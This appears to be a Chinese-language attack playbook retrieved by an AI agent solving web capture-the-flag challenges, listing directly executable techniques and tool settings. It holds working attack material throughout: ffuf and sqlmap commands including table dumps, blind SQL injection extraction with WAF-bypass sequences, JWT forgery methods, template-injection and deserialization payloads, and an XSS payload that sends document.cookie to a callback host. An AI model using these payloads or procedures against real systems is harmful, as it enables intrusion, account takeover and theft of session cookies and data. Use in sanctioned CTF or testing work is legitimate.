# Web 渗透模式手册（web_patterns）

本手册供 `search_docs` 按需检索，覆盖 Web 接口枚举、CLI 规范与注入/越权标准化排查顺序。每条自成一段，可直接执行。

## 接口枚举与 ffuf 规范（ffuf enumeration）
目录/参数枚举统一走 `bash_exec` 调 `ffuf`，字典 `/app/wordlists/common_web.txt`（约 3000 行，覆盖常见 API 路径、管理后台、备份文件与查询参数）。规范参数：`ffuf -u http://TARGET/FUZZ -w /app/wordlists/common_web.txt -t 20 -maxtime 25 -mc 200,204,301,302,307,401,403,405 -s`。铁律：`-t ≤ 25`、`-maxtime ≤ 25`（适配 bash_exec 30s 默认超时）；软 404 场景加 `-ac` 自动校准；参数爆破加 `-fs <基准大小>` 过滤；响应大时优先 `-mc` 白名单。前端路由从 JS 抓：`curl -s <js> | grep -oE '"/[a-zA-Z0-9_/.-]+"'`。

## sqlmap 非交互快检约束（sqlmap batch constraints）
注入快检必须 `--batch` 且严格限速：`sqlmap -u "http://TARGET/item?id=1" --batch --threads=3 --level=2 --risk=1 --timeout=8 --retries=1 --time-sec=2 --flush-session --technique=BEU`。铁律：严禁省略 `--batch`（交互式会挂死）；`--threads ≤ 5`；禁止无目标的全库 dump（超 120s 被进程组强杀）；拿到库名/表名后定向 `--tables` / `--dump -T users --stop=10`。盲注优先自写 `python_exec` 二分脚本（`save_name` 复用），比 sqlmap 更省轮次。

## SQLi 盲注二分提取（SQLi blind binary search）
判 oracle 类型（报错/布尔/延时）后，`python_exec` 用 httpx AsyncClient 按 ASCII 32-126 折半逐字符提取（每字符约 7 请求），脚本 `save_name` 存入 custom_scripts_dir 跨题复用；禁止逐轮手猜。Allowlist/WAF 绕过按序轮换：URL 编码 → 双重 URL 编码 → `/**/` 注释插值 → 大小写混写 → 等价函数（`MID/SUBSTR/LEFT`）→ HPP 参数污染（`?id=1&id=1'`）→ chunked 分块。

## JWT 鉴权测试顺序（JWT auth testing）
`python_exec` + pyjwt 免验解码 Header/Payload；依次验证：`alg=none` 空签名、RS256→HS256 公钥混淆、`kid` 路径穿越（`../../dev/null` 空密钥）、`jku`/`x5u` 注入（配 `callback_listener` 验证回连）、弱密钥词表爆破。命中后换角色 claim 重放全部路由。

## 模板注入与反序列化（SSTI deserialization）
SSTI 探测载荷：`{{7*7}}` / `${7*7}` / `<%=7*7%>` / `#{7*7}` 定引擎（Jinja2/Twig/Freemarker/Pug/ERB），沙箱过滤用 `attr()` / `request.args` / `__globals__` 间接属性访问。反序列化按报错/头定栈：PHP 检查 `unserialize()` / `phar://` 包装器（`python_exec` 生成精确长度 `O:ClassName:...` 串，注意私有属性 `\x00ClassName\x00prop` 需 URL 编码）；Python 检测 Base64 `gASV...` pickle 魔数与 `yaml.load` 不安全调用；Java 关注 ysoserial gadget 链特征。

## SSRF XXE 盲 XSS 外带验证（OOB callback_listener）
盲打外带统一流程：`callback_listener(action="start")` 获取可达回调 URL → 注入 payload（SSRF 打内网/元数据、XXE 带外实体、XSS `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))`）→ `callback_listener(action="poll")` 收证据。DOM XSS 与管理员 Bot 场景优先 `browser_inspect`（`navigate`+`js_expr`）确认真实 DOM 与 Cookie。

## 权限越界与业务逻辑（IDOR business logic）
多角色 `http_client` `session_name` 罐（`user`/`admin` 各一）交叉重放：换 id/角色/对象引用测水平→垂直越权；业务逻辑测负数、跳步、改价改量；并发竞争用 `python_exec` AsyncClient/多线程打双花/限购/TOCTOU。每个端点登记黑板 `target`（`surface_type=http_route`，`untested→probing→exploited|dead`）。

## 多 Flag 节奏（multi-flag rhythm）
`PARTIAL FLAG ACCEPTED` 表示还有 Flag：子域、其他角色、管理面板、API 各自藏分；回黑板目标清单挑下一个未测节点；每发现用工具实证后才 `submit_flag`。
